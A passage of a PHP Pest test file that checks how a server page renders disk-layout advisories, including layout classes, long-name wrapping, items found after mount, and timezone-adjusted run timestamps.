        'guest_script_content' => "guest: mkfs + mount\n",
        'generated_at' => now(),
    ]);

    $this->actingAs($f['user']);

    $response = $this->get(route('servers.show', $f['server']))
        ->assertOk();

    $html = $response->getContent();

    expect($html)->toContain('data-test="advisory-stepper-scroll"')
        ->and($html)->toContain('overflow-x-auto')
        ->and($html)->toContain('min-w-max')
        ->and(substr_count($html, 'flex flex-col gap-2 sm:flex-row sm:items-center sm:justify-between'))->toBe(2)
        ->and($html)->toContain('break-all')
        ->and($html)->toContain('flex flex-col items-start gap-2 sm:flex-row sm:items-center sm:justify-between');
});

it('keeps a long advisory volume name clear of the status badge', function (): void {
    $user = User::factory()->create();
    $server = Server::factory()->create(['user_id' => $user->id]);

    $hostFact = HostFact::factory()->proxmoxGuest(ProxmoxGuestType::VM)->create([
        'server_id' => $server->id,
        'proxmox_storage_pools' => ['local-zfs'],
        ...makeAdvisoryUiHostFixture(),
    ]);

    $longName = str_repeat('X', 64);

    $item = StorageItem::factory()->create([
        'server_id' => $server->id,
        'name' => $longName,
        'host_path' => '/var/lib/docker/cache',
        'mount_path' => '/cache',
        'size_bytes' => 10 * 1024 ** 3,
    ]);

    Classification::factory()->create([
        'storage_item_id' => $item->id,
        'data_nature' => DataNature::DERIVED,
        'tier' => Tier::CONFIDENT,
    ]);

    $this->actingAs($user);

    $response = $this->get(route('servers.show', $server))->assertOk();

    $html = $response->getContent();

    expect($html)->toContain('flex flex-col gap-2 sm:flex-row sm:items-start sm:justify-between')
        ->and($html)->toContain('Detected')
        ->and($html)->toMatch('/<h3\b[^>]*break-words[^>]*>\s*'.preg_quote($longName, '/').'\s*<\/h3>/');
});

it('renders a flagged item discovered after mount on refresh', function (): void {
    $f = makeAdvisoryUiServer();

    $this->actingAs($f['user']);

    $component = Livewire::test('pages::servers.show', ['server' => $f['server']]);

    $newItem = StorageItem::factory()->create([
        'server_id' => $f['server']->id,
        'name' => 'deferred_cache',
        'host_path' => '/var/lib/docker/deferred-cache',
        'mount_path' => '/deferred-cache',
        'size_bytes' => 10 * 1024 ** 3,
    ]);

    Classification::factory()->create([
        'storage_item_id' => $newItem->id,
        'data_nature' => DataNature::DERIVED,
        'tier' => Tier::CONFIDENT,
    ]);

    $component->call('$refresh')
        ->assertSee('deferred_cache');

    expect(DiskLayoutAdvisory::where('storage_item_id', $newItem->id)->exists())->toBeTrue()
        ->and(DiskLayoutAdvisory::where('storage_item_id', $newItem->id)->first()->status)->toBe(DiskLayoutAdvisoryStatus::DETECTED);
});

it('renders the confirmed run timestamp in the user timezone', function (): void {
    Carbon::setTestNow(Carbon::parse('2026-01-15 10:00:00', 'UTC'));

    $f = makeAdvisoryUiServer();
    $f['user']->update(['timezone' => 'Asia/Jerusalem']);

    $advisory = DiskLayoutAdvisory::factory()->create([
        'storage_item_id' => $f['item']->id,
        'proxmox_guest_type' => ProxmoxGuestType::VM,
        'status' => DiskLayoutAdvisoryStatus::SCRIPT_GENERATED,
        'script_content' => '#!/usr/bin/env bash',
        'generated_at' => now(),
    ]);

    $this->actingAs($f['user']);

    Livewire::test('pages::servers.show', ['server' => $f['server']])
        ->call('confirmRun', $advisory->id)
        ->assertSee('2026-01-15 12:00');

    Carbon::setTestNow();
});
